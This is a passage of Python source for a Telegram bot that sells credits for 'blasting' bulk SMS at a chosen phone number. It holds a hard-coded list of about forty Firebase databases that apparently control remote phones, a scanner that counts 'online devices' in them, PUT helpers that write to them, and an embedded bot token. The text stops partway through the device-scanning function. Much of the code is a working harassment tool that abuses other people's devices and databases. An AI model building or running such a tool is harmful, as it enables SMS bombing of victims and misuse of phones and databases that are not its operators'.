import asyncio
import html
import io
import json
import logging
import os
import random
import re
import string
import threading
import time
from collections import defaultdict
from copy import deepcopy
from datetime import datetime

import aiohttp
from aiogram import Bot, Dispatcher, F, Router
from aiogram.exceptions import TelegramAPIError, TelegramBadRequest, TelegramRetryAfter
from aiogram.filters import Command, CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import (
    BufferedInputFile,
    CallbackQuery,
    FSInputFile,
    KeyboardButton,
    Message,
    ReplyKeyboardMarkup,
)

# ========== FILE LOCK FOR RACE CONDITION PROTECTION ==========
_DB_LOCK = threading.Lock()

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s — %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("BlastBot")

# ========== PREMIUM EMOJI IDs ==========
EMOJI_FIRE = "5289722755871162900"  # 🔥
EMOJI_STAR = "5372849966689566579"  # ⭐
EMOJI_ROCKET = "5359664288241829619"  # 🚀
EMOJI_CROWN = "6237927637906364256"  # 👑
EMOJI_SHIELD = "6235476345451716705"  # 🛡
EMOJI_MONEY = "6244678063775289843"  # 💰
EMOJI_PHONE = "6239930832128056797"  # 📱
EMOJI_CHECK = "4958689671950369798"  # ✅
EMOJI_CROSS = "4958900559139570572"  # ❌
EMOJI_WARNING = "4958526153955476488"  # ⚠️
EMOJI_LOCK = "4956719506027185156"  # 🔒
EMOJI_GIFT = "5084613633418199991"  # 🎁
EMOJI_BELL = "5098265504796115765"  # 🔔
EMOJI_GEAR = "5116414868357907335"  # ⚙️
EMOJI_VIDEO = "5372849966689566579"  # 📹

FIRE_EFFECT_ID = "5104841245755180586"

SMALL_CAPS_MAP = str.maketrans(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
    "ᴀʙᴄᴅᴇғɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢᴀʙᴄᴅᴇғɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢ0123456789",
)


def sc(text: str) -> str:
    return text.translate(SMALL_CAPS_MAP)


def em(emoji_id: str, fallback: str = "⭐") -> str:
    if emoji_id:
        return f'<tg-emoji emoji-id="{emoji_id}">{fallback}</tg-emoji>'
    return fallback


# ========== CLEAN COLORFUL REPLY KEYBOARDS ONLY ==========
def color_btn(text: str, style: str = "primary") -> KeyboardButton:
    return KeyboardButton(
        text=text,
        style=style if style in ["primary", "success", "danger"] else None,
    )


def user_main_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [color_btn("🚀 Start Blast", "success"), color_btn("📹 Videos", "primary")],
            [
                color_btn("💰 Credits", "primary"),
                color_btn("🎁 Redeem", "primary"),
                color_btn("👥 Refer", "primary"),
            ],
            [
                color_btn("📊 Stats", "primary"),
                color_btn("📜 History", "primary"),
                color_btn("ℹ️ Info", "primary"),
            ],
            [color_btn("💳 Buy Credits", "success"), color_btn("🛑 Stop Blast", "danger")],
        ],
        resize_keyboard=True,
    )


def owner_main_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [color_btn("🚀 Start Blast", "success"), color_btn("👥 User Management", "primary")],
            [
                color_btn("👑 Admin Management", "primary"),
                color_btn("🔥 Firebase & Media", "primary"),
            ],
            [
                color_btn("💰 Credits & Redeem", "success"),
                color_btn("📢 Broadcast & Stats", "primary"),
            ],
            [
                color_btn("🔗 Force Join Hub", "primary"),
                color_btn("🔒 Security Shield", "danger"),
            ],
            [color_btn("⚙️ System Settings", "primary"), color_btn("🛑 Stop Blast", "danger")],
        ],
        resize_keyboard=True,
    )


def admin_main_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [color_btn("🚀 Start Blast", "success"), color_btn("👥 User Management", "primary")],
            [color_btn("📹 Manage Videos", "primary"), color_btn("📢 Broadcast", "primary")],
            [color_btn("📊 API Stats", "primary"), color_btn("🛑 Stop Blast", "danger")],
        ],
        resize_keyboard=True,
    )


# --- SUB MENUS ---
def kb_user_mgmt() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [color_btn("👥 View All Users", "primary")],
            [color_btn("🚫 Ban User", "danger"), color_btn("✅ Unban User", "success")],
            [color_btn("🔙 Back to Owner Panel", "danger")],
        ],
        resize_keyboard=True,
    )


def kb_admin_mgmt() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [
                color_btn("👑 Manage Super Admins", "primary"),
                color_btn("🛡 Manage Admins", "primary"),
            ],
            [color_btn("🔙 Back to Owner Panel", "danger")],
        ],
        resize_keyboard=True,
    )


def kb_firebase_media() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [
                color_btn("🔥 Add Firebase (URL/File)", "primary"),
                color_btn("🔍 Check Duplicates", "primary"),
            ],
            [
                color_btn("📥 Download Firebases", "success"),
                color_btn("📹 Manage Videos", "primary"),
            ],
            [color_btn("🔙 Back to Owner Panel", "danger")],
        ],
        resize_keyboard=True,
    )


def kb_credits_redeem() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [
                color_btn("➕ Add Single User", "success"),
                color_btn("➖ Deduct Single User", "danger"),
            ],
            [
                color_btn("💰 Add All Users", "success"),
                color_btn("💰 Deduct All Users", "danger"),
            ],
            [color_btn("🎁 Generate Redeem Code", "primary")],
            [color_btn("🔙 Back to Owner Panel", "danger")],
        ],
        resize_keyboard=True,
    )


def kb_broadcast_stats() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [color_btn("📢 Send Broadcast", "primary")],
            [color_btn("📊 API Stats", "primary"), color_btn("📜 Activity Log", "primary")],
            [color_btn("🔙 Back to Owner Panel", "danger")],
        ],
        resize_keyboard=True,
    )


def kb_force_join() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [
                color_btn("➕ Add Channel Link", "success"),
                color_btn("🔄 Toggle Force Join", "primary"),
            ],
            [color_btn("🗑 Clear All Channels", "danger")],
            [color_btn("🔙 Back to Owner Panel", "danger")],
        ],
        resize_keyboard=True,
    )


def kb_security_shield() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [color_btn("🔒 Protect Number", "danger"), color_btn("🔓 Unprotect Number", "success")],
            [
                color_btn("🔐 View Protected List", "primary"),
                color_btn("📊 Track Number History", "primary"),
            ],
            [color_btn("🔙 Back to Owner Panel", "danger")],
        ],
        resize_keyboard=True,
    )


def kb_system_settings() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [
                color_btn("🔄 Toggle Free Mode", "primary"),
                color_btn("🎁 Set Refer Bonus", "primary"),
            ],
            [color_btn("📋 SMS DB Overview", "primary"), color_btn("📤 Export Script", "success")],
            [color_btn("📜 Export Full Logs", "primary")],
            [color_btn("🔙 Back to Owner Panel", "danger")],
        ],
        resize_keyboard=True,
    )


def cancel_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[[color_btn("❌ Cancel", "danger")]],
        resize_keyboard=True,
    )


def speed_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [
                color_btn("🚀 Fast Speed", "danger"),
                color_btn("⚡ Medium Speed", "primary"),
                color_btn("🐢 Slow Speed", "success"),
            ],
            [color_btn("❌ Cancel", "danger")],
        ],
        resize_keyboard=True,
    )


# ========== NUMBER SANITIZATION & NORMALIZATION ==========
def normalize_number(raw: str) -> str | None:
    cleaned = re.sub(r"[^\d+]", "", raw.strip())
    if not cleaned:
        return None
    if cleaned.startswith("+"):
        digits = cleaned[1:]
        if digits.isdigit() and 7 <= len(digits) <= 15:
            return cleaned
        return None
    if cleaned.isdigit():
        if len(cleaned) == 10:
            return f"+91{cleaned}"
        elif len(cleaned) == 12 and cleaned.startswith("91"):
            return f"+{cleaned}"
        elif 7 <= len(cleaned) <= 15:
            return f"+{cleaned}"
    return None


MAIN_OWNER = 7714653869
SUPER_ADMIN_NAME = "@USAREDDY"
SUPER_ADMIN_LINK = "https://t.me/+huNMYHednWxjNGU1"
SUPER_ADMINS = [7714653869]

BOT_TOKEN = "9081659196:AAGJXP3KxZScvcx4zBoEnBbR1aL_vUcp_N4"
LOG_CHANNEL_ID = -1005908968598

_DATA_FILE = "blastdata.json"
_VERSION = "3.0 REBEL"
_PROGRESS_UPDATE_INTERVAL = 2.0
_BACKGROUND_SCAN_INTERVAL = 60.0

SPEED_FAST = 0.05
SPEED_MEDIUM = 0.2
SPEED_SLOW = 0.5
SPEED_DEFAULT = SPEED_MEDIUM

RAW_DEFAULT_URLS = [
    "https://bunty-51bcc-default-rtdb.firebaseio.com/",
    "https://rdg-by-default-rtdb.firebaseio.com/",
    "https://vdgsh-623ed-default-rtdb.firebaseio.com/",
    "https://loddysingh-6d511-default-rtdb.firebaseio.com/",
    "https://hopital-new-12-default-rtdb.firebaseio.com/",
    "https://pehla-panel-green-default-rtdb.firebaseio.com/",
    "https://pmkal-72db3-default-rtdb.firebaseio.com/",
    "https://strange-2e4aa-default-rtdb.firebaseio.com/",
    "https://chfjfj-c2857-default-rtdb.firebaseio.com/",
    "https://sep12-aea6d-default-rtdb.firebaseio.com/",
    "https://manish-ea556-default-rtdb.firebaseio.com/",
    "https://admin-panel-khanashif-default-rtdb.firebaseio.com/",
    "https://jpicku-47790-default-rtdb.firebaseio.com/",
    "https://faak-9cb47-default-rtdb.firebaseio.com/",
    "https://gyggffgggg78890--default-rtdb.firebaseio.com/",
    "https://rohitadmin-c723e-default-rtdb.firebaseio.com/",
    "https://totla-panel-default-rtdb.firebaseio.com/",
    "https://axayyyyyy-default-rtdb.firebaseio.com/",
    "https://jdjfjii-default-rtdb.firebaseio.com/",
    "https://gggggg-5199c-default-rtdb.firebaseio.com/",
    "https://chudgy-1cdca-default-rtdb.firebaseio.com/",
    "https://jeko-c11ef-default-rtdb.firebaseio.com/",
    "https://anup-f900e-default-rtdb.firebaseio.com/",
    "https://jannu-c03ea-default-rtdb.firebaseio.com/",
    "https://maxbhai-b8d3a-default-rtdb.firebaseio.com/",
    "https://aashish-2e04c-default-rtdb.firebaseio.com/",
    "https://kishm-1d858-default-rtdb.firebaseio.com/",
    "https://tested-d85ca-default-rtdb.firebaseio.com/",
    "https://raj-admin-nokia-default-rtdb.firebaseio.com/",
    "https://customer-1b7ca-default-rtdb.firebaseio.com/",
    "https://desi-742d2-default-rtdb.firebaseio.com/",
    "https://rich-people-19e06-default-rtdb.firebaseio.com/",
    "https://aug1-ea7c9-default-rtdb.firebaseio.com/",
    "https://tika3-a400c-default-rtdb.firebaseio.com/",
    "https://admin-panel-b2935-default-rtdb.firebaseio.com/",
    "https://ritesh0001-ea582-default-rtdb.firebaseio.com/",
    "https://backup2nd-default-rtdb.firebaseio.com/",
    "https://tagor-69a7b-default-rtdb.firebaseio.com/",
    "https://dogla-de225-default-rtdb.firebaseio.com/",
    "https://yellow-panel-rto-default-rtdb.firebaseio.com/",
    "https://gaming-32d97-default-rtdb.firebaseio.com/",
    "https://syst6-5ee6d-default-rtdb.firebaseio.com/",
    "https://pmsjdj-default-rtdb.firebaseio.com/",
]

DEFAULT_FIREBASES = [
    {
        "id": f"fb_{i+1}",
        "url": u,
        "label": u.replace("https://", "").split(".")[0],
        "added_at": int(time.time()),
    }
    for i, u in enumerate(RAW_DEFAULT_URLS)
]


async def send_fire_effect_private(bot: Bot, chat_id: int):
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=4)) as session:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
            payload = {"chat_id": chat_id, "text": "🔥", "message_effect_id": FIRE_EFFECT_ID}
            async with session.post(url, json=payload) as resp:
                res = await resp.json()
                if res.get("ok"):
                    msg_id = res["result"]["message_id"]
                    await asyncio.sleep(2)
                    del_url = f"https://api.telegram.org/bot{BOT_TOKEN}/deleteMessage"
                    await session.post(del_url, json={"chat_id": chat_id, "message_id": msg_id})
    except Exception as e:
        log.warning(f"Fire Effect Trigger Failed: {e}")


async def send_channel_log(bot: Bot, text: str):
    try:
        await bot.send_message(LOG_CHANNEL_ID, text, parse_mode="HTML")
    except Exception as e:
        log.error(f"Failed to send channel log: {e}")


async def background_backup_sender(bot: Bot):
    log.info("Background JSON Backup Task STARTED")
    while True:
        try:
            await asyncio.sleep(3600)
            if os.path.exists(_DATA_FILE):
                caption_text = (
                    f"📦 <b>AUTOMATIC DATABASE BACKUP</b>\n\n"
                    f"📅 <b>Date & Time:</b> <code>{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</code>\n"
                    f"📂 <b>File:</b> <code>{_DATA_FILE}</code>"
                )
                await bot.send_document(
                    chat_id=LOG_CHANNEL_ID,
                    document=FSInputFile(_DATA_FILE),
                    caption=caption_text,
                    parse_mode="HTML",
                )
                log.info("Automatic database backup successfully sent to log channel.")
        except asyncio.CancelledError:
            break
        except Exception as e:
            log.error(f"Failed to send automatic database backup: {e}")


class UserSession:
    __slots__ = [
        "uid",
        "cancelled",
        "sent",
        "failed",
        "task",
        "start_time",
        "lock",
        "number",
        "target_uid",
        "blast_data",
    ]

    def __init__(self, uid: int):
        self.uid = uid
        self.cancelled = False
        self.sent = 0
        self.failed = 0
        self.task = None
        self.start_time = time.time()
        self.lock = asyncio.Lock()
        self.number = None
        self.target_uid = None
        self.blast_data = None


USER_SESSIONS = {}
SESSIONS_LOCK = asyncio.Lock()
CACHED_DEVICES = []
LAST_SCAN_TIME = 0
SCANNING_IN_PROGRESS = False
SCAN_STATUS = f"{em(EMOJI_WARNING, '⏳')} ɴᴏᴛ sᴛᴀʀᴛᴇᴅ"
DEVICE_HEALTH_LOG = []
FB_DEVICE_COUNTS = {}
SCAN_LOCK = asyncio.Lock()
PROTECTED_NUMBERS = {}


class S(StatesGroup):
    send_number = State()
    send_message = State()
    send_speed = State()
    send_count = State()
    redeem_code = State()
    add_firebase = State()
    add_owner = State()
    add_admin = State()
    ban_user = State()
    unban_user = State()
    broadcast = State()
    fj_add_link = State()
    add_credits_uid = State()
    add_credits_amount = State()
    deduct_credits_uid = State()
    deduct_credits_amount = State()
    gen_redeem_credits = State()
    gen_redeem_uses = State()
    set_ref_credits = State()
    protect_number = State()
    unprotect_number = State()
    track_number = State()
    add_all_credits_amount = State()
    deduct_all_credits_amount = State()
    add_video = State()


def _default_data() -> dict:
    return {
        "owners": [MAIN_OWNER],
        "admins": [],
        "banned": [],
        "free_mode": False,
        "approved": [],
        "firebases": deepcopy(DEFAULT_FIREBASES),
        "users": {},
        "stats": {"total_sent": 0, "total_failed": 0, "api_usage": {}},
        "premium": {"ref_credits": 3},
        "force_join": {"enabled": False, "channels": []},
        "pricing": {"plans": []},
        "redeem_codes": {},
        "settings": {"ref_credits": 3, "max_owners": 6},
        "sms_history": {},
        "activity_log": [],
        "protected_numbers": {},
        "videos": [],
    }


def load() -> dict:
    default = _default_data()
    try:
        with _DB_LOCK:
            if os.path.exists(_DATA_FILE):
                if os.path.getsize(_DATA_FILE) == 0:
                    save(default)
                    return default
                with open(_DATA_FILE, "r", encoding="utf-8") as f:
                    data = json.load(f)

                for k, v in default.items():
                    if k not in data:
                        data[k] = v
                if MAIN_OWNER not in data.get("owners", []):
                    data.setdefault("owners", []).insert(0, MAIN_OWNER)

                valid_fbs = []
                for i, fb in enumerate(data.get("firebases", [])):
                    if isinstance(fb, dict) and fb.get("url"):
                        raw_u = str(fb["url"]).strip()
                        match = re.search(
                            r"https?://[a-zA-Z0-9\-]+(?:\.firebaseio\.com|\.firebasedatabase\.app)/?",
                            raw_u,
                        )
                        if match:
                            clean_url = match.group(0)
                            if not clean_url.endswith("/"):
                                clean_url += "/"
                            fb_copy = dict(fb)
                            fb_copy["url"] = clean_url
                            if not fb_copy.get("id"):
                                fb_copy["id"] = f"fb_{i+1}_" + "".join(
                                    random.choices(string.ascii_lowercase + string.digits, k=4)
                                )
                            valid_fbs.append(fb_copy)

                data["firebases"] = valid_fbs

                for uid_str, u in data.get("users", {}).items():
                    if isinstance(u, dict):
                        u.setdefault("credits", 0)
                        u.setdefault("sms_history", [])
                        u.setdefault("manual_added_credits", 0)
                global PROTECTED_NUMBERS
                PROTECTED_NUMBERS = data.get("protected_numbers", {})
                return data
    except Exception as e:
        log.error(f"Safe Load error: {e}")

    save(default)
    return default


def save(d: dict):
    try:
        with _DB_LOCK:
            d["protected_numbers"] = PROTECTED_NUMBERS
            temp_file = _DATA_FILE + ".tmp"
            with open(temp_file, "w", encoding="utf-8") as f:
                json.dump(d, f, indent=2, ensure_ascii=False)
            os.replace(temp_file, _DATA_FILE)
    except Exception as e:
        log.error(f"Safe Save error: {e}")


def reg_user(uid: int, name: str, d: dict) -> bool:
    k = str(uid)
    if k not in d["users"]:
        d["users"][k] = {
            "name": name,
            "uses": 0,
            "credits": 0,
            "manual_added_credits": 0,
            "joined_at": int(time.time()),
            "refer_code": None,
            "referred_by": None,
            "sms_history": [],
        }
        return True
    return False


def log_activity(d: dict, action: str, uid: int, details: str = ""):
    d.setdefault("activity_log", []).append(
        {"timestamp": int(time.time()), "uid": uid, "action": action, "details": details}
    )
    if len(d["activity_log"]) > 1000:
        d["activity_log"] = d["activity_log"][-1000:]


def is_main_owner(uid: int) -> bool:
    return uid == MAIN_OWNER


def is_owner(uid: int, d: dict) -> bool:
    return uid in d.get("owners", [MAIN_OWNER]) or uid in SUPER_ADMINS


def is_admin(uid: int, d: dict) -> bool:
    return is_owner(uid, d) or uid in d.get("admins", [])


def is_banned(uid: int, d: dict) -> bool:
    return uid in d.get("banned", [])


def can_use(uid: int, d: dict) -> bool:
    if is_banned(uid, d):
        return False
    if is_admin(uid, d):
        return True
    if d.get("free_mode"):
        return True
    if uid in d.get("approved", []):
        return True
    return False


def role_tag(uid: int, d: dict) -> str:
    if is_main_owner(uid):
        return f"{em(EMOJI_CROWN, '👑')} ᴍᴀɪɴ ᴏᴡɴᴇʀ"
    if is_owner(uid, d):
        return f"{em(EMOJI_CROWN, '🔱')} ᴏᴡɴᴇʀ"
    if uid in d.get("admins", []):
        return f"{em(EMOJI_SHIELD, '🛡')} ᴀᴅᴍɪɴ"
    if uid in d.get("approved", []):
        return f"{em(EMOJI_CHECK, '✅')} ᴀᴘᴘʀᴏᴠᴇᴅ"
    if d.get("free_mode"):
        return f"{em(EMOJI_GIFT, '🆓')} ғʀᴇᴇ ᴜsᴇʀ"
    return f"{em(EMOJI_CROSS, '❌')} ɴᴏ ᴀᴄᴄᴇss"


def get_user_credits(uid: int, d: dict) -> int:
    return d.get("users", {}).get(str(uid), {}).get("credits", 0)


def add_credits(uid: int, amount: int, d: dict, is_manual: bool = False):
    k = str(uid)
    if k not in d.get("users", {}):
        d["users"][k] = {"credits": 0, "manual_added_credits": 0}
    d["users"][k]["credits"] = d["users"][k].get("credits", 0) + amount
    if is_manual:
        d["users"][k]["manual_added_credits"] = (
            d["users"][k].get("manual_added_credits", 0) + amount
        )


def deduct_credits(uid: int, amount: int, d: dict) -> bool:
    k = str(uid)
    if k in d.get("users", {}):
        current = d["users"][k].get("credits", 0)
        if current >= amount:
            d["users"][k]["credits"] = current - amount
            return True
        else:
            d["users"][k]["credits"] = 0
            return True
    return False


def generate_user_refer_code(uid: int, d: dict) -> str:
    k = str(uid)
    if k in d.get("users", {}) and d["users"][k].get("refer_code"):
        return d["users"][k]["refer_code"]
    while True:
        code = "REF" + "".join(random.choices(string.ascii_uppercase + string.digits, k=8))
        exists = any(
            u.get("refer_code") == code
            for u in d.get("users", {}).values()
            if isinstance(u, dict)
        )
        if not exists:
            break
    if k in d.get("users", {}):
        d["users"][k]["refer_code"] = code
    return code


def process_referral(new_uid: int, code: str, d: dict) -> tuple:
    referrer_uid = None
    for uid_str, udata in d.get("users", {}).items():
        if isinstance(udata, dict) and udata.get("refer_code") == code:
            referrer_uid = int(uid_str)
            break
    if not referrer_uid:
        return False, f"{em(EMOJI_CROSS, '❌')} ɪɴᴠᴀʟɪᴅ ʀᴇғᴇʀʀᴀʟ ᴄᴏᴅᴇ!", None
    if referrer_uid == new_uid:
        return False, f"{em(EMOJI_CROSS, '❌')} ᴀᴘɴᴀ ᴄᴏᴅᴇ ᴋʜᴜᴅ ᴜsᴇ ɴᴀʜɪɴ ᴋᴀʀ sᴀᴋᴛᴇ!", None
    if d["users"].get(str(new_uid), {}).get("referred_by"):
        return False, f"{em(EMOJI_CROSS, '❌')} ᴀᴀᴘ ᴘᴇʜʟᴇ sᴇ ʀᴇғᴇʀ ʜᴏ ᴄʜᴜᴋᴇ ʜᴀɪɴ!", None
    ref_credits = d.get("settings", {}).get("ref_credits", 3)
    add_credits(new_uid, ref_credits, d, is_manual=False)
    add_credits(referrer_uid, ref_credits, d, is_manual=False)
    d["users"][str(new_uid)]["referred_by"] = referrer_uid
    save(d)
    return (
        True,
        f"{em(EMOJI_GIFT, '🎉')} ᴡᴇʟᴄᴏᴍᴇ! ᴀᴀᴘᴋᴏ {ref_credits} ᴄʀᴇᴅɪᴛs ᴍɪʟᴇ ʜᴀɪɴ!",
        referrer_uid,
    )


async def send_random_video(bot: Bot, chat_id: int, caption: str = ""):
    try:
        d = load()
        videos = d.get("videos", [])
        if videos:
            video_item = random.choice(videos)
            try:
                await bot.send_video(chat_id, video=video_item, caption=caption, parse_mode="HTML")
            except Exception as e:
                log.error(f"Failed to send random video: {e}")
                if caption:
                    try:
                        await bot.send_message(chat_id, caption, parse_mode="HTML")
                    except Exception:
                        pass
    except Exception as e:
        log.error(f"send_random_video error: {e}")


# ========== ORIGINAL / OLD PROGRESS BAR & TEXT FORMAT ==========
def progress_bar(current: int, total: int, width: int = 20) -> str:
    if total <= 0:
        return "░" * width
    filled = min(width, int(width * current / total))
    return "█" * filled + "░" * (width - filled)


def progress_text(
    sent: int,
    failed: int,
    total: int,
    credits: int = None,
    speed_label: str = "⚡ MEDIUM",
) -> str:
    bar = progress_bar(sent + failed, total)
    percent = int(((sent + failed) / total) * 100) if total > 0 else 0
    lines = [
        f"{em(EMOJI_WARNING, '⏳')} <b>{sc('sending sms...')}</b>\n",
        f"{bar} <b>{percent}%</b>\n",
        f"{em(EMOJI_CHECK, '✅')} sᴇɴᴛ: <b>{sent}</b>",
        f"{em(EMOJI_CROSS, '❌')} ғᴀɪʟᴇᴅ: <b>{failed}</b>",
        f"{em(EMOJI_STAR, '📊')} ᴘʀᴏɢʀᴇss: <b>{sent + failed}</b> / <b>{total}</b>",
        f"{em(EMOJI_ROCKET, '⚡')} sᴘᴇᴇᴅ: <b>{speed_label}</b>\n",
    ]
    if credits is not None:
        lines.append(f"{em(EMOJI_MONEY, '💳')} ᴄʀᴇᴅɪᴛs ʟᴇғᴛ: <b>{credits}</b>")
    lines.append(f"\n<i>{em(EMOJI_WARNING, '🛑')} sᴛᴏᴘ ʙᴜᴛᴛᴏɴ ᴅᴀʙᴀʏᴇɪɴ ᴀɢᴀʀ ʙᴇᴇᴄʜ ᴍᴇɪɴ ʀᴏᴋɴᴀ ʜᴏ.</i>")
    return "\n".join(lines)


def mask_number(number: str) -> str:
    if len(number) <= 4:
        return number
    return number[:2] + "******" + number[-4:]


def get_scan_status() -> str:
    global SCAN_STATUS, CACHED_DEVICES, LAST_SCAN_TIME, SCANNING_IN_PROGRESS

    if SCANNING_IN_PROGRESS:
        return f"{em(EMOJI_WARNING, '⏳')} sᴄᴀɴɴɪɴɢ..."

    if not CACHED_DEVICES:
        return f"{em(EMOJI_CROSS, '🔴')} ɴᴏ ᴅᴇᴠɪᴄᴇs"

    device_count = len(CACHED_DEVICES)
    time_diff = time.time() - LAST_SCAN_TIME

    if time_diff < 60:
        return f"{em(EMOJI_CHECK, '🟢')} {device_count} ᴅᴇᴠɪᴄᴇs"
    elif time_diff < 300:
        return f"{em(EMOJI_WARNING, '🟡')} {device_count} ᴅᴇᴠɪᴄᴇs ({int(time_diff/60)}ᴍ ᴏʟᴅ)"
    else:
        return f"{em(EMOJI_CROSS, '🔴')} {device_count} ᴅᴇᴠɪᴄᴇs ({int(time_diff/60)}ᴍ ᴏʟᴅ)"


async def background_firebase_scanner(bot: Bot):
    global CACHED_DEVICES, LAST_SCAN_TIME, SCANNING_IN_PROGRESS, SCAN_STATUS, DEVICE_HEALTH_LOG

    log.info("Background Firebase Scanner STARTED")
    first_scan_done = False

    while True:
        try:
            async with SCAN_LOCK:
                if SCANNING_IN_PROGRESS:
                    await asyncio.sleep(5)
                    continue
                SCANNING_IN_PROGRESS = True

            SCAN_STATUS = f"{em(EMOJI_WARNING, '🔍')} sᴄᴀɴɴɪɴɢ ғɪʀᴇʙᴀsᴇ ᴀᴘɪs..."
            start_scan = time.time()

            d = load()
            fbs = d.get("firebases", [])
            total_db_count = len(fbs)

            if not fbs:
                SCAN_STATUS = f"{em(EMOJI_WARNING, '⚠️')} ɴᴏ ғɪʀᴇʙᴀsᴇ ᴅʙs ᴄᴏɴғɪɢᴜʀᴇᴅ"
                CACHED_DEVICES = []
                async with SCAN_LOCK:
                    SCANNING_IN_PROGRESS = False
                await asyncio.sleep(_BACKGROUND_SCAN_INTERVAL)
                continue

            devices = await get_all_online_devices(d)
            scan_duration = time.time() - start_scan

            CACHED_DEVICES = devices

            for fb in fbs:
                if isinstance(fb, dict) and "id" in fb:
                    fb_id = fb["id"]
                    fb_label = fb.get("label", fb.get("url", "")[:30])
                    fb_online = sum(
                        1 for dv in devices if isinstance(dv, dict) and dv.get("fb_id") == fb_id
                    )
                    FB_DEVICE_COUNTS[fb_id] = {
                        "label": fb_label,
                        "online": fb_online,
                        "last_update": int(time.time()),
                    }
            LAST_SCAN_TIME = time.time()

            health_entry = {
                "timestamp": int(time.time()),
                "devices_found": len(devices),
                "dbs_scanned": total_db_count,
                "duration_sec": round(scan_duration, 2),
                "status": "healthy" if devices else "no_devices",
            }
            DEVICE_HEALTH_LOG.append(health_entry)
            if len(DEVICE_HEALTH_LOG) > 100:
                DEVICE_HEALTH_LOG = DEVICE_HEALTH_LOG[-100:]

            if devices:
                SCAN_STATUS = f"{em(EMOJI_CHECK, '🟢')} {len(devices)} ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ | ʟᴀsᴛ: {fmt_time(int(time.time()))}"
                log.info(
                    f"[BG-SCAN] {len(devices)} devices online | {total_db_count} DBs | {scan_duration:.1f}s"
                )

                current_fb_ids = {fb["id"] for fb in fbs if isinstance(fb, dict) and "id" in fb}
                stale_fb_ids = [k for k in FB_DEVICE_COUNTS if k not in current_fb_ids]
                for stale in stale_fb_ids:
                    FB_DEVICE_COUNTS.pop(stale, None)

                if not first_scan_done:
                    try:
                        await bot.send_message(
                            MAIN_OWNER,
                            f"{em(EMOJI_ROCKET, '🚀')} <b>{sc('background scanner active!')}</b>\n\n"
                            f"{em(EMOJI_PHONE, '📱')} ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ: <b>{len(devices)}</b>\n"
                            f"{em(EMOJI_FIRE, '🔥')} ғɪʀᴇʙᴀsᴇ ᴅʙs: <b>{total_db_count}</b>\n"
                            f"{em(EMOJI_GEAR, '🔄')} ᴀᴜᴛᴏ-sᴄᴀɴ: ᴇᴠᴇʀʏ <b>1 ᴍɪɴᴜᴛᴇ</b>\n"
                            f"{em(EMOJI_WARNING, '⏱')} sᴄᴀɴ ᴛɪᴍᴇ: <b>{scan_duration:.1f}s</b>\n\n"
                            f"<i>{sc('bot is now running in ultra mode with per-user sessions.')}</i>",
                            parse_mode="HTML",
                        )
                    except Exception as e:
                        log.warning(f"Owner notify failed: {e}")
                    first_scan_done = True
            else:
                SCAN_STATUS = (
                    f"{em(EMOJI_CROSS, '🔴')} ɴᴏ ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ | ʟᴀsᴛ: {fmt_time(int(time.time()))}"
                )

        except asyncio.CancelledError:
            break
        except Exception as e:
            SCAN_STATUS = f"{em(EMOJI_CROSS, '❌')} ᴇʀʀᴏʀ: {str(e)[:30]}"
            log.error(f"[BG-SCAN] Error: {e}")
        finally:
            async with SCAN_LOCK:
                SCANNING_IN_PROGRESS = False

        await asyncio.sleep(_BACKGROUND_SCAN_INTERVAL)


def get_cached_devices() -> list:
    return CACHED_DEVICES


async def fb_get(base_url: str, path: str) -> dict:
    url = base_url.rstrip("/") + path
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=3)) as s:
            async with s.get(url) as r:
                if r.status == 200:
                    txt = (await r.text()).strip()
                    if txt == "null" or not txt:
                        return {}
                    return json.loads(txt)
    except Exception as e:
        log.warning(f"fb_get {url}: {e}")
    return {}


async def fb_put(base_url: str, path: str, payload: dict) -> bool:
    url = base_url.rstrip("/") + path
    for attempt in range(2):
        try:
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=2.0)) as s:
                async with s.put(url, json=payload) as r:
                    if 200 <= r.status < 300:
                        return True
        except Exception as e:
            log.warning(f"fb_put attempt {attempt+1}: {e}")
        await asyncio.sleep(0.1 * (attempt + 1))
    return False


def device_is_online(device_data: dict) -> bool:
    if not isinstance(device_data, dict):
        return False
    return any(
        [
            device_data.get("isOnline"),
            device_data.get("online"),
            device_data.get("connected"),
            device_data.get("status") in ("online", "active", True, 1),
        ]
    )


# ========== DEVICE SCANNER (MULTIPLY ON DUPLICATES) ==========
async def get_all_online_devices(d: dict) -> list:
    fbs = d.get("firebases", [])
    if not fbs:
        return []

    # Map each unique URL to its devices once for fast network performance
